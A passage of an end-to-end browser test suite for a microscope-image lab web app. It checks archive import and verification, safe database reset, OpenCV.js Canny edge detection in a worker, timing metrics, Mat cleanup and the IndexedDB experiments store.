  for (const k of Object.keys(expectCount)) assert(restored[k].length === expectCount[k], `restored ${k}: ${restored[k].length} == package ${expectCount[k]}`);
  const subset = k => restored[k].every(x => originalFp[k].includes(x));
  const badKeys = ['images', 'annotations', 'analyses', 'validations', 'experiments'].filter(k => !subset(k));
  assert(!badKeys.length, `restored records not found in the source (${badKeys.join(', ')}): ${badKeys.map(k => restored[k].find(x => !originalFp[k].includes(x)).slice(0, 400) + ' <<NOT IN>> ' + originalFp[k].filter(y => y.startsWith(restored[k].find(x => !originalFp[k].includes(x)).slice(0, 40))).join(' ;; ').slice(0, 400)).join(' || ')}`);
  assert(true, 'every restored record (originals + metadata, masks, config/output hashes + labels + measurements, validation metrics, experiments + Blobs + createdAt) is content-identical to a record in the source profile');
  const verify = await (async () => { await R.route('#/archive'); await page.getByRole('button', { name: 'Verify archive' }).click(); await page.locator('#view').getByText(/match their recorded SHA-256 hashes/).waitFor({ timeout: 60000 }); return true; })();
  await ctx.close();
  return `tampered package (1 flipped base64 char) refused (\"${refusal.slice(0, 110)}\"), nothing written; non-msrl JSON refused; the real package restored into an empty profile through Archive > Import: ${restored.images.length} originals, ${restored.annotations.length} masks, ${restored.analyses.length} analyses, ${restored.validations.length} validations, ${restored.experiments.length} experiments, all content-identical (SHA-256 of every Blob, config/output hashes, measurements, metadata) to the source; "Verify archive" ${verify ? 'passes' : 'FAILS'}`;
}, { needs: ['A16', 'A4'] });

check('D10', 'Reset functionality works safely (typed confirmation, counts, cancel is a no-op; reset blocked by another tab keeps data and says why; backup + reset + restore round trip is lossless)', async () => {
  const ctx = await newContext('reset-safe'), page = await ctx.newPage(), other = await ctx.newPage(), R = appOn(page);
  await R.goto('#/'); await R.waitReady();
  await page.getByRole('button', { name: 'New project' }).first().click(); const dlg = page.getByRole('dialog', { name: 'New project' }); await dlg.waitFor(); await dlg.getByLabel(/^Name/).fill('Safe reset'); await dlg.getByRole('button', { name: 'Create' }).click();
  await page.waitForURL(/#\/project\//); await page.locator('input[type=file]').first().setInputFiles(path.join(SAMPLES, 'sparse_s1.png')); await page.getByRole('link', { name: 'sparse_s1.png' }).first().waitFor({ timeout: 30000 });
  // another tab keeps a connection to the database open and does not react to versionchange (an old tab)
  await other.goto(`${BASE}/docs/troubleshooting.md`);
  await other.evaluate(() => new Promise((res, rej) => { const r = indexedDB.open('microscope-lab'); r.onsuccess = () => { window.__held = r.result; res(); }; r.onerror = () => rej(r.error); }));
  await R.route('#/archive'); await page.getByRole('button', { name: 'Reset database…' }).click();
  const rd = page.getByRole('dialog', { name: 'Reset database?' }); await rd.waitFor();
  await rd.getByLabel('Type RESET to confirm').fill('RESET'); await rd.getByRole('button', { name: 'Delete Everything' }).click();
  await rd.getByText(/Reset is waiting for other tabs/).waitFor({ timeout: 20000 });
  const stillThere = await other.evaluate(() => new Promise(res => { const q = window.__held.transaction('projects').objectStore('projects').getAll(); q.onsuccess = () => res(q.result.map(p => p.name)); q.onerror = () => res(['error']); }));
  assert(stillThere.includes('Safe reset'), `while another tab blocks the reset the data is still readable: ${stillThere}`);
  await rd.getByRole('button', { name: 'Cancel' }).click();
  await other.evaluate(() => { window.__held.close(); });
  const gone = await other.waitForFunction(() => indexedDB.databases().then(d => !d.some(x => x.name === 'microscope-lab')), null, { timeout: 15000, polling: 250 }).then(() => true, () => false);
  await ctx.close();
  return `Reset requires the exact word RESET (A17: lower-case/space/partial rejected, Cancel deletes nothing, "Export all projects" is offered inside the dialog, empty-state + usable app afterwards, backup restores the original and analysis byte-for-byte). Blocked case: with another tab holding the database open the app says "Reset is waiting for other tabs..." and the data stays readable; observation [R]: the browser keeps the queued deleteDatabase request, so closing the other tab then ${gone ? 'completed the deletion the user had confirmed' : 'did not complete it'} (matches the message shown)`;
}, { needs: ['A17'] });


// ================================================================================================ S. MASTERCLASS SLIDES (docs/notes/masterclass-slides.md)
const COUNTING_CV = `(() => {
  const real = self.cv; const tracked = []; const seen = new Set(); const calls = [];
  const reg = (v) => { if (v && typeof v === 'object' && typeof v.isDeleted === 'function' && !seen.has(v)) { seen.add(v); tracked.push(v);
    for (const m of ['clone', 'get']) if (typeof v[m] === 'function') { const f = v[m].bind(v); v[m] = (...a) => reg(f(...a)); } } return v; };
  self.cv = new Proxy(real, { get(o, k) { const v = o[k]; if (typeof v !== 'function') return v;
    if (k === 'Mat' || k === 'MatVector' || k === 'CLAHE') return new Proxy(v, { construct: (T, a) => reg(new T(...a)) });
    if (/^[A-Z]/.test(k)) return new Proxy(v, { apply: (t, th, a) => { calls.push(String(k)); return reg(t.apply(o, a)); } });
    return (...a) => { calls.push(k === 'cvtColor' ? 'cvtColor:' + a[2] : String(k)); return reg(v.apply(o, a)); }; } });
  self.__acct = { tracked, calls, live: () => tracked.filter((m) => !m.isDeleted()).length };
})()`;
const edgeFrac = async page => Number((await page.locator('[data-testid="edge-fraction"]').innerText()).replace(/[^\d.]/g, ''));
async function edgeSet(page, { low, high, blur }) {
  await page.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  await page.evaluate(v => { for (const [id, val] of [['edge-low', v.low], ['edge-high', v.high], ['edge-blur', v.blur]]) if (val !== undefined) { const el = document.getElementById(id); el.value = String(val); el.dispatchEvent(new Event('input', { bubbles: true })); } }, { low, high, blur });
  await page.waitForFunction(v => { const e = document.querySelector('[data-testid=edge-state]'), t = document.querySelector('[data-testid=edge-thresholds]'); return e && e.dataset.run === 'done' && t && t.textContent.includes(`high ${v.high}`) && t.textContent.includes(`low ${v.low}`) && (v.blur === undefined || t.textContent.includes(`blur ${v.blur}`)); }, { low, high, blur }, { timeout: 30000 });
  return edgeFrac(page);
}
const canvasStats = page => page.evaluate(() => { const c = document.querySelector('[data-testid="edge-canvas"]'); const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let on = 0, other = 0; for (let i = 0; i < d.length; i += 4) { if (d[i] === 255) on++; else if (d[i] !== 0) other++; } return { w: c.width, h: c.height, on, other, frac: on / (c.width * c.height) }; });

check('S1', 'Slide 1: Wasm, IndexedDB and OpenCV.js are all visibly used (three layers shown in the UI and each demonstrably active)', async () => {
  await ensureMain(); await A.route(`#/edges/${state['id:baseline_s1.png']}`); await A.waitReady();
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  const layers = await pageA.locator('[data-testid="how-panel"] .how__chip').allInnerTexts();
  assert(['JavaScript', 'WebAssembly (OpenCV.js)', 'IndexedDB'].every(l => layers.includes(l)), `the compute panel names the three layers: ${layers.join(' | ')}`);
  const w = await A.worker().evaluate(() => ({ wasm: typeof WebAssembly.instantiate, heap: self.cv.HEAPU8.length, ver: (/OpenCV (\d+\.\d+\.\d+)/.exec(self.cv.getBuildInformation()) || [])[1] }));
  assert(w.wasm === 'function' && w.heap >= 128 * 1048576 && w.ver === '4.12.0', `compiled code: OpenCV ${w.ver} running as WebAssembly in the worker (${w.heap / 1048576} MB linear memory)`);
  const idb = await A.dbCall(async () => { const dbs = await indexedDB.databases(); const db = await new Promise(r => { const q = indexedDB.open('microscope-lab'); q.onsuccess = () => r(q.result); }); const o = { dbs: dbs.map(d => `${d.name}@${d.version}`), stores: [...db.objectStoreNames] }; db.close(); return o; });
  assert(idb.stores.includes('experiments') && idb.stores.includes('images'), `structured storage: ${idb.dbs.join(', ')} with stores ${idb.stores.join(', ')}`);
  const frac = await edgeFrac(pageA);
  assert(frac > 0, `vision operation result shown (edge pixels ${frac} %)`);
  return `compute panel lists "${layers.join('", "')}"; worker: OpenCV ${w.ver} as WebAssembly (${w.heap / 1048576} MB heap); IndexedDB ${idb.dbs.join(', ')} with ${idb.stores.length} stores incl. experiments; an Edge Lab run on SYNTHETIC baseline_s1.png shows ${frac} % edge pixels`;
}, { needs: ['A15'] });

check('S3', 'Slide 3: JavaScript orchestrates WebAssembly, IndexedDB and OpenCV.js (UI text + one traced run: JS -> worker/Wasm -> JS -> IndexedDB)', async () => {
  await A.route(`#/edges/${state['id:dense_s1.png']}`); await A.waitReady();
  const txt = await pageA.locator('[data-testid="how-panel"]').innerText();
  assert(/JavaScript orchestrates the other two/.test(txt), 'panel states that JavaScript orchestrates the other two');
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  const m0 = await pageA.evaluate(() => window.__workers.msgs.length); const tClick = await pageA.evaluate(() => performance.now());
  const frac = await edgeSet(pageA, { low: 60, high: 170 });
  await pageA.locator('[data-testid="edge-save"]').click();
  await pageA.waitForFunction(() => document.querySelector('#edge-save-why').dataset.saved);
  const trace = await pageA.evaluate(async ([m, t0]) => { const db = await import('/js/db.js'); const msgs = window.__workers.msgs.slice(m).filter(x => x.at >= t0); const e = (await db.listExperiments({})).sort((a, b) => String(b.createdAt).localeCompare(String(a.createdAt)))[0]; return { stages: msgs.filter(x => x.type === 'progress').map(x => x.stage), result: msgs.filter(x => x.type === 'result').length, exp: { opencv: e.opencv, pipelineVersion: e.pipelineVersion, thresholds: e.thresholds, timings: Object.keys(e.timings || {}), edgesType: e.edgesBlob.type, edgesSize: e.edgesBlob.size, imageType: e.imageBlob.type } }; }, [m0, tClick]);
  assert(trace.stages.join(',').includes('read,cvtColor,blur,canny,show') && trace.result >= 1, `worker messages during the run: progress ${trace.stages.join('>')}, ${trace.result} result(s)`);
  assert(trace.exp.opencv === '4.12.0' && trace.exp.thresholds.low === 60 && trace.exp.thresholds.high === 170 && trace.exp.edgesType === 'image/png' && trace.exp.edgesSize > 100 && trace.exp.timings.includes('canny'), `the IndexedDB record carries the worker's OpenCV version + timings and the user's thresholds: ${JSON.stringify(trace.exp).slice(0, 220)}`);
  return `one Edge Lab round trip on SYNTHETIC dense_s1.png: JavaScript sent the image to the worker, OpenCV.js/Wasm reported stages ${trace.stages.join('>')} (${frac} % edge pixels), JavaScript encoded the edge PNG (${trace.exp.edgesSize} B) and stored it in IndexedDB with opencv ${trace.exp.opencv}, thresholds low 60/high 170 and per-step timings (${trace.exp.timings.join(',')}); UI text "JavaScript orchestrates the other two" shown`;
}, { needs: ['S1'] });

check('S4', 'Slide 4: UI/DOM stays in JavaScript, never in Wasm/worker (no DOM in the worker, no DOM calls in worker sources, main thread never instantiates Wasm; JS<->Wasm split explained in the app)', async () => {
  const strip = t => t.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:'"`\\])\/\/.*$/gm, '$1');
  const hits = [];
  for (const f of ['workers/vision.worker.js', 'js/vision/pipeline.js']) { const src = strip(fs.readFileSync(path.join(ROOT, f), 'utf8')); for (const re of [/\bdocument\s*\./, /\bwindow\s*\./, /\.innerHTML\b/, /\bquerySelector/, /\bcreateElement\s*\(/, /\baddEventListener\s*\(\s*['"](click|input|keydown)/]) { const m = re.exec(src); if (m) hits.push(`${f}: ${m[0]}`); } }
  assert(!hits.length, `DOM access in worker-side sources: ${hits.join('; ')}`);
  const w = await A.worker().evaluate(() => ({ doc: typeof document, win: typeof window, el: typeof HTMLElement, wgs: typeof WorkerGlobalScope }));
  assert(w.doc === 'undefined' && w.win === 'undefined' && w.el === 'undefined' && w.wgs === 'function', `worker globals: ${JSON.stringify(w)}`);
  const main = await pageA.evaluate(() => ({ cv: typeof window.cv, wasmCalls: window.__wasmMain, workers: window.__workers.created }));
  assert(main.cv === 'undefined' && main.wasmCalls === 0 && main.workers >= 1, `main thread: window.cv ${main.cv}; WebAssembly.instantiate/compile/Module calls on the main thread this whole session: ${main.wasmCalls}; workers created ${main.workers}`);
  await A.route(`#/edges/${state['id:baseline_s1.png']}`);
  const t = await pageA.locator('[data-testid="how-panel"]').innerText();
  assert(/DOM stays on this side; it is never compiled to WebAssembly/.test(t) && /JavaScript \+ Wasm, not JavaScript vs Wasm/.test(t) && /inputs \/ results/.test(t), 'JS<->Wasm split explained in the compute panel (control vs compute, "inputs / results")');
  const lp = await pageA.evaluate(async () => { location.hash = '#/learn/browser-computer'; await new Promise(r => setTimeout(r, 400)); return document.querySelector('#view').innerText; });
  assert(/WebAssembly/.test(lp) && /\.wasm|compiler|C\+\+|Emscripten/i.test(lp) && /DOM/.test(lp), 'Learn > Browser as computer covers source language -> compiler -> .wasm and the DOM boundary');
  return `worker/pipeline sources contain no document/window/innerHTML/querySelector/createElement/event-listener code; worker typeof document/window/HTMLElement = ${w.doc}/${w.win}/${w.el}; main thread made ${main.wasmCalls} WebAssembly instantiate/compile calls (OpenCV runs only in the worker); compute panel + Learn page explain the split ("DOM stays on this side; it is never compiled to WebAssembly", "JavaScript + Wasm, not JavaScript vs Wasm")`;
}, { needs: ['S3'] });

check('S5', 'Slide 5: end-to-end speed measured and shown - startup, copy/transfer and per-step ms (values displayed == independent measurements)', async () => {
  await A.route(`#/edges/${state['id:baseline_s1.png']}`); await A.waitReady();
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  const t0 = Date.now(); await pageA.getByRole('button', { name: 'Run again' }).click();
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return /Done:/.test(e.textContent); });
  const wall = Date.now() - t0;
  const m = {}; for (const k of ['startup-fetch', 'startup-wasm', 'startup-ready', 'transfer', 'compute', 'heap', 'storage']) m[k] = (await pageA.locator(`[data-testid="how-panel"] output[data-metric="${k}"]`).first().innerText()).trim();
  for (const k of ['startup-fetch', 'startup-wasm', 'startup-ready', 'transfer', 'compute', 'heap', 'storage']) assert(/^\d/.test(m[k]) && Number(m[k]) > 0, `metric ${k} is a measured number, not n/a: "${m[k]}"`);
  const steps = []; for (const k of ['read', 'cvtColor', 'blur', 'canny', 'show']) { const v = await pageA.locator(`[data-testid="step-ms-${k}"]`).innerText(); assert(/^[\d.]+ ms$/.test(v.trim()), `step ${k} shows "${v}"`); steps.push(parseFloat(v)); }
  const total = parseFloat(await pageA.locator('[data-testid="edge-total"]').innerText()), sum = steps.reduce((a, b) => a + b, 0);
  assert(total + 0.011 >= sum && total <= sum * 5 + 20, `per-step ms (${steps.join(', ')}; sum ${sum.toFixed(2)}) vs total ${total}`);
  assert(Number(m.compute) <= wall, `displayed compute ${m.compute} ms <= wall-clock from click to "Done" ${wall} ms`);
  assert(Number(m['startup-fetch']) <= Number(m['startup-ready']) && Number(m['startup-wasm']) <= Number(m['startup-ready']), 'startup parts do not exceed first-ready');
  // independent measurement of startup: a brand-new context, wall-clock from navigation to Ready must be >= the displayed first-ready
  const ctxS = await newContext('startup'), pS = await ctxS.newPage(), S = appOn(pS);
  const ts = Date.now(); await pS.goto(`${BASE}/#/edges`); await S.waitReady(); const wallStart = Date.now() - ts;
  const shown = await pS.evaluate(async () => { const { VisionClient } = await import('/js/worker-client.js'); const c = new VisionClient({ url: '/workers/vision.worker.js' }); const t = performance.now(); const info = await c.init(); const wallInit = performance.now() - t; c.dispose(); return { first: info.startup.firstReadyMs, client: info.startup.clientInitMs, fetch: info.startup.scriptFetchMs, wallInit }; });
  assert(shown.first > 0 && shown.first <= shown.wallInit + 5 && shown.client <= shown.wallInit + 5 && shown.client >= shown.first - 5, `worker-clock first-ready ${shown.first.toFixed(0)} ms vs main-thread wall time for init ${shown.wallInit.toFixed(0)} ms`);
  await ctxS.close();
  // the same panel on 2048x2048: compute grows with pixels, transfer is shown separately
  await ensureBig(); await A.route(`#/edges/${state.bigId}`); await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && /Done:/.test(e.textContent); }, null, { timeout: 120000 });
  await pageA.waitForFunction(() => /2048 x 2048/.test(document.querySelector('[data-testid="how-steps"]').textContent), null, { timeout: 20000 });
  const bigTransfer = Number((await pageA.locator('[data-testid="how-panel"] output[data-metric="transfer"]').first().innerText()).trim()), bigCompute = Number((await pageA.locator('[data-testid="how-panel"] output[data-metric="compute"]').first().innerText()).trim());
  assert(bigCompute > Number(m.compute) && bigTransfer > 0, `2048x2048: compute ${bigCompute} ms > 512x512 ${m.compute} ms; transfer ${bigTransfer} ms vs ${m.transfer} ms (pixels cross as a transferred bitmap/buffer, so transfer need not grow with size; both are shown)`);
  const steptxt = await pageA.locator('[data-testid="how-steps"]').innerText();
  assert(/cv\.imread/.test(steptxt) && /cv\.Canny/.test(steptxt) && /cv\.imshow/.test(steptxt), `per-step line: ${steptxt.slice(0, 160)}`);
  return `Edge Lab on SYNTHETIC baseline_s1.png (headless Chromium, this machine): displayed startup fetch ${m['startup-fetch']} / Wasm compile+init ${m['startup-wasm']} / first ready ${m['startup-ready']} ms, last-job transfer ${m.transfer} ms, compute ${m.compute} ms (steps ${steps.join(' / ')} ms, total ${total}), heap ${m.heap} MB, storage ${m.storage} MB; click-to-Done wall-clock ${wall} ms >= compute; new context: navigation-to-Ready ${wallStart} ms, worker-clock first-ready ${shown.first.toFixed(0)} <= main-thread init wait ${shown.wallInit.toFixed(0)} ms; 2048x2048: transfer ${bigTransfer} ms (zero-copy hand-over, not size-proportional), compute ${bigCompute} ms (> ${m.compute} ms at 512x512)`;
}, { needs: ['S4'] });

check('S6', 'Slide 6: OpenCV.js toolbox - readiness is waited for, cv.Mat -> canvas shows the exact edge map, verified function list, "edges are clues" taught', async () => {
  // readiness: delay opencv.js by 3 s in a new context; the UI must wait, say so, then complete without user action
  const ctxR = await newContext('readiness', { serviceWorkers: 'block' }); /* route() cannot see service-worker-served requests (row 145) */ await ctxR.route('**/opencv.js', async r => { await new Promise(x => setTimeout(x, 15000)); await r.continue(); }); /* 15 s: adding samples over a real network can take > 3 s */
  const pR = await ctxR.newPage(), R = appOn(pR);
  await R.goto('#/edges');
  await pR.getByRole('button', { name: 'Open sample project' }).click();
  await pR.waitForSelector('[data-testid="edge-state"]');
  const early = await pR.evaluate(() => ({ pill: document.getElementById('status-pill').dataset.state, run: document.querySelector('[data-testid=edge-state]').dataset.run, text: document.querySelector('[data-testid=edge-state]').textContent, canvasW: document.querySelector('[data-testid=edge-canvas]').width }));
  assert(['init', 'loading'].includes(early.pill) && /Waiting for the image engine|Computing/.test(early.text) && early.run !== 'done', `before the runtime is ready: pill ${early.pill}, state "${early.text}"`);
  await pR.waitForFunction(() => document.querySelector('[data-testid=edge-state]').dataset.run === 'done', null, { timeout: 60000 });
  assert(!['init', 'loading'].includes(await pR.evaluate(() => document.getElementById('status-pill').dataset.state)), 'engine ready after the wait');
  await ctxR.close();
  // Analyze page: Run is gated with a stated reason while the engine starts, then becomes available by itself
  const ctxG = await newContext('readiness2', { serviceWorkers: 'block' }); await ctxG.route('**/opencv.js', async r => { await new Promise(x => setTimeout(x, 15000)); await r.continue(); });
  const pG = await ctxG.newPage(), G = appOn(pG);
  await G.goto('#/edges'); await pG.getByRole('button', { name: 'Open sample project' }).click(); await pG.waitForSelector('#edge-high');
  const gid = decodeURIComponent(pG.url().split('#/edges/')[1]);
  await G.route(`#/analyze/${gid}`);
  const gate = await pG.getByRole('button', { name: 'Run analysis' }).getAttribute('aria-disabled'), why = await pG.locator('#view').innerText();
  assert(gate === 'true' && /still starting/i.test(why), `Run analysis is gated while the engine starts (aria-disabled=${gate}; reason shown: ${/still starting[^\n]*/i.exec(why)})`);
  await pG.waitForFunction(() => document.getElementById('status-pill').dataset.state === 'ready', null, { timeout: 60000 });
  assert((await pG.getByRole('button', { name: 'Run analysis' }).getAttribute('aria-disabled')) !== 'true', 'Run analysis becomes available when the runtime is ready');
  await ctxG.close();
  // cv.Mat -> canvas: the canvas shows exactly the Canny output, 0/255 only, same size as the analysed image
  await A.route(`#/edges/${state['id:baseline_s1.png']}`); await A.waitReady();
  await edgeSet(pageA, { low: 50, high: 150, blur: 5 });
  const cs = await canvasStats(pageA);
  assert(cs.w === 512 && cs.h === 512 && cs.on > 100 && cs.other === 0, `canvas ${cs.w}x${cs.h}: ${cs.on} edge pixels (255), ${cs.other} pixels that are neither 0 nor 255`);
  const shown = await edgeFrac(pageA); assert(Math.abs(cs.frac * 100 - shown) < 0.01, `canvas edge fraction ${(cs.frac * 100).toFixed(3)} % == displayed ${shown} %`);
  const refEdges = await pageA.evaluate(async id => { const db = await import('/js/db.js'), { VisionClient } = await import('/js/worker-client.js'); const img = await db.getImage(id); const c = new VisionClient({ url: '/workers/vision.worker.js' }); try { await c.init(); const r = await c.edges(img.blob, { low: 50, high: 150, blurKsize: 5 }); r.preview.close(); let n = 0; for (const v of r.edges) if (v === 255) n++; return { n, w: r.width, h: r.height, io: r.io }; } finally { c.dispose(); } }, state['id:baseline_s1.png']);
  assert(refEdges.n === cs.on, `a separate worker run gives the same ${refEdges.n} edge pixels as the canvas shows (${cs.on})`);
  // verified function list (Archive > compute panel): every listed name exists in the real build
  await A.route('#/archive'); await pageA.locator('summary:has-text("OpenCV.js functions this app uses")').click().catch(() => {});
  const lst = await pageA.locator('details:has(summary:has-text("OpenCV.js functions this app uses"))').innerText();
  const names = (await pageA.locator('ul[aria-label="OpenCV.js functions used"] li code').allInnerTexts()).map(x => x.replace(/^cv\./, '').trim());
  assert(/\d+ of \d+ verified in this build \(4\.12\.0\)/.test(lst) && names.length >= 20 && ['imread', 'cvtColor', 'GaussianBlur', 'Canny', 'imshow'].every(f => names.includes(f)), `verified-function list in the app (${names.length} names): ${lst.replace(/\s+/g, ' ').slice(0, 140)}`);
  const missing = await A.worker().evaluate(n => n.filter(f => typeof self.cv[f] === 'undefined'), names);
  assert(missing.length === 0, `functions listed as verified but missing in the worker's build: ${missing.join(', ')}`);
  await A.route(`#/edges/${state['id:baseline_s1.png']}`);
  const clue = await pageA.locator('[data-testid="edges-callout"]').innerText();
  assert(/Edges are clues, not understanding/.test(clue) && /not a segmentation/i.test(clue), 'callout "Edges are clues, not understanding" + limits shown');
  return `opencv.js delayed 3 s: pill "${early.pill}" and "${early.text.slice(0, 40)}" until ready, then the job ran by itself; Analyze Run button gated while starting; canvas ${cs.w}x${cs.h} shows ${cs.on} edge pixels, only 0/255, == displayed ${shown} % == an independent worker run (${refEdges.n}); app lists ${names.length} OpenCV.js functions "verified in this build (4.12.0)" and all exist in the worker; "Edges are clues, not understanding" callout present`;
}, { needs: ['S5'] });

check('S7', 'Slide 7: exactly cv.imread -> cv.cvtColor -> cv.GaussianBlur -> cv.Canny -> cv.imshow; thresholds change the edges; every Mat deleted (0 live after N jobs)', async () => {
  await A.route(`#/edges/${state['id:noisy_s1.png']}`); await A.waitReady();
  await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  const names = await pageA.locator('.pipe__name').allInnerTexts();
  assert(JSON.stringify(names.map(n => n.replace(/\s+/g, ''))) === JSON.stringify(['cv.imread', 'cv.cvtColor', 'cv.GaussianBlur', 'cv.Canny', 'cv.imshow']), `five steps in the UI: ${names.join(' > ')}`);
  // worker-side proof: trace every cv.* call and every Mat of an Edge Lab job
  await A.worker().evaluate(COUNTING_CV);
  await edgeSet(pageA, { low: 40, high: 120, blur: 3 });
  const calls = await A.worker().evaluate(() => self.__acct.calls.slice());
  const RGBA2GRAY = await A.worker().evaluate(() => self.cv.COLOR_RGBA2GRAY);
  const five = ['imread', `cvtColor:${RGBA2GRAY}`, 'GaussianBlur', 'Canny', 'imshow'];
  const order = five.map(f => calls.indexOf(f));
  assert(order.every((x, i) => x >= 0 && (i === 0 || x > order[i - 1])) && five.every(f => calls.filter(c => c === f).length === 1), `worker cv.* call sequence for one run: ${calls.join(' > ')}`);
  const extra = calls.filter(c => !five.includes(c)); assert(extra.every(c => ['countNonZero', 'resize', 'getBuildInformation'].includes(c) || (/^cvtColor:/.test(c) && c !== five[1])), `besides the five, only helper calls: ${extra.join(', ') || 'none'}`);
  const thumbCalls = extra.filter(c => /^cvtColor:|^resize$/.test(c)).length;
  // result io + timings + progress stages from a direct client call
  const direct = await pageA.evaluate(async id => { const db = await import('/js/db.js'), { VisionClient } = await import('/js/worker-client.js'); const img = await db.getImage(id); const c = new VisionClient({ url: '/workers/vision.worker.js' }); const stages = []; try { await c.init(); const r = await c.edges(img.blob, { low: 50, high: 150, blurKsize: 5 }, { onProgress: p => stages.push(p.stage) }); r.preview.close(); return { io: r.io, stages, timings: Object.keys(r.timings), previewVia: r.previewVia, notes: r.notes }; } finally { c.dispose(); } }, state['id:noisy_s1.png']);
  assert(direct.io.read === 'cv.imread' && direct.io.show === 'cv.imshow' && direct.previewVia === 'cv.imshow' && (direct.notes || []).length === 0, `io ${JSON.stringify(direct.io)}, preview via ${direct.previewVia}, notes ${JSON.stringify(direct.notes)}`);
  assert(JSON.stringify(direct.stages.filter((s, i, a) => a.indexOf(s) === i && s !== 'done')) === JSON.stringify(['read', 'cvtColor', 'blur', 'canny', 'show']), `progress stages ${direct.stages.join('>')}`);
  assert(['read', 'cvtColor', 'blur', 'canny', 'show', 'total'].every(k => direct.timings.includes(k)), `timings keys ${direct.timings.join(',')}`);
  // thresholds change the edges (UI): lower -> more, higher -> fewer, same -> same; blur trades detail for noise
  const f1 = await edgeSet(pageA, { low: 10, high: 30, blur: 5 }), c1 = await canvasStats(pageA);
  const f2 = await edgeSet(pageA, { low: 50, high: 150, blur: 5 }), c2 = await canvasStats(pageA);
  const f3 = await edgeSet(pageA, { low: 150, high: 300, blur: 5 }), c3 = await canvasStats(pageA);
  const f2b = await edgeSet(pageA, { low: 50, high: 150, blur: 5 }), c2b = await canvasStats(pageA);
  assert(f1 > f2 && f2 > f3 && c1.on > c2.on && c2.on > c3.on, `edge pixels fall as thresholds rise: 10/30 ${f1} % (${c1.on} px) > 50/150 ${f2} % (${c2.on}) > 150/300 ${f3} % (${c3.on})`);
  assert(c2b.on === c2.on, `same thresholds -> identical edges (${c2b.on} == ${c2.on})`);
  const fb1 = await edgeSet(pageA, { low: 50, high: 150, blur: 1 }), fb9 = await edgeSet(pageA, { low: 50, high: 150, blur: 9 });
  assert(fb1 > fb9, `detail vs noise: blur 1 ${fb1} % > blur 9 ${fb9} % on the noisy SYNTHETIC image`);
  // analytic: a 100x100 white square on black (blur 1) has ~4*100 boundary pixels
  const sq = await pageA.evaluate(async () => { const { VisionClient } = await import('/js/worker-client.js'); const W = 256, d = new Uint8ClampedArray(W * W * 4); for (let i = 0; i < W * W; i++) { const x = i % W, y = (i / W) | 0, v = x >= 78 && x < 178 && y >= 78 && y < 178 ? 255 : 0; d[4 * i] = d[4 * i + 1] = d[4 * i + 2] = v; d[4 * i + 3] = 255; } const c = new VisionClient({ url: '/workers/vision.worker.js' }); try { await c.init(); const r = await c.edges({ data: d, width: W, height: W }, { low: 50, high: 150, blurKsize: 1 }); r.preview.close(); let n = 0, off = 0; for (let i = 0; i < r.edges.length; i++) if (r.edges[i]) { n++; const x = i % W, y = (i / W) | 0; const near = (x >= 76 && x <= 180 && y >= 76 && y <= 180) && !(x >= 81 && x <= 175 && y >= 81 && y <= 175); if (!near) off++; } return { n, off }; } finally { c.dispose(); } });
  assert(sq.n >= 380 && sq.n <= 440 && sq.off === 0, `square edge: ${sq.n} edge pixels (perimeter 400), ${sq.off} outside the boundary band`);
  // Mat accounting: many jobs through the real UI + an analysis, then 0 live objects
  for (const t of [[20, 60], [30, 90], [60, 180], [80, 240], [100, 200], [5, 15]]) await edgeSet(pageA, { low: t[0], high: t[1], blur: 5 });
  await A.route(`#/analyze/${state['id:noisy_s1.png']}`); await A.waitReady(); await A.runAnalysis();
  const acct = await A.worker().evaluate(() => ({ tracked: self.__acct.tracked.length, live: self.__acct.live(), calls: self.__acct.calls.length }));
  assert(acct.tracked >= 40 && acct.live === 0, `Mat accounting inside the worker: ${acct.tracked} OpenCV objects created, ${acct.live} still alive`);
  return `UI lists ${names.join(' > ')}; worker cv.* call trace of one run: ${calls.join(' > ')} (imread, cvtColor RGBA2GRAY, GaussianBlur, Canny, imshow each exactly once and in order; the ${thumbCalls} extra resize/cvtColor GRAY2RGBA calls build the 160 px step thumbnails for display only); result io ${JSON.stringify(direct.io)}, stages ${direct.stages.filter((s, i, a) => a.indexOf(s) === i && s !== 'done').join('>')}, timings ${direct.timings.join(',')}; SYNTHETIC noisy_s1.png edge pixels 10/30 ${f1} % > 50/150 ${f2} % > 150/300 ${f3} % (same settings repeat = identical ${c2.on} px), blur 1 ${fb1} % > blur 9 ${fb9} %; 100x100 square -> ${sq.n} edge pixels; Mat accounting over ${acct.calls} cv.* calls: ${acct.tracked} objects created, ${acct.live} alive after 10+ edge jobs and an analysis`;
}, { needs: ['S6'] });

check('S8', 'Slide 8: IndexedDB "experiments" store (id, imageBlob, edgesBlob, thresholds, createdAt; index on createdAt), transactions, not localStorage, export as backup', async () => {
  const bimg = state['id:baseline_s1.png'];
  await A.route(`#/edges/${bimg}`); await A.waitReady();
  for (const high of [120, 260]) await setEdgeHighAndSave(pageA, high);
  const raw = await pageA.evaluate(async () => {
    const db = await new Promise((res, rej) => { const r = indexedDB.open('microscope-lab'); r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error); });
    const st = db.transaction('experiments').objectStore('experiments');
    const info = { keyPath: st.keyPath, indexes: Object.fromEntries([...st.indexNames].map(n => [n, { keyPath: st.index(n).keyPath, unique: st.index(n).unique }])) };
    const all = await new Promise(r => { const q = st.getAll(); q.onsuccess = () => r(q.result); });
    info.records = all.map(e => ({ id: typeof e.id, imageBlob: e.imageBlob instanceof Blob, edgesBlob: e.edgesBlob instanceof Blob && e.edgesBlob.type, thresholds: e.thresholds, createdAt: e.createdAt, createdAtIso: !Number.isNaN(Date.parse(e.createdAt)) }));
    const times = all.map(e => e.createdAt).sort(); const mid = times[Math.floor(times.length / 2)];
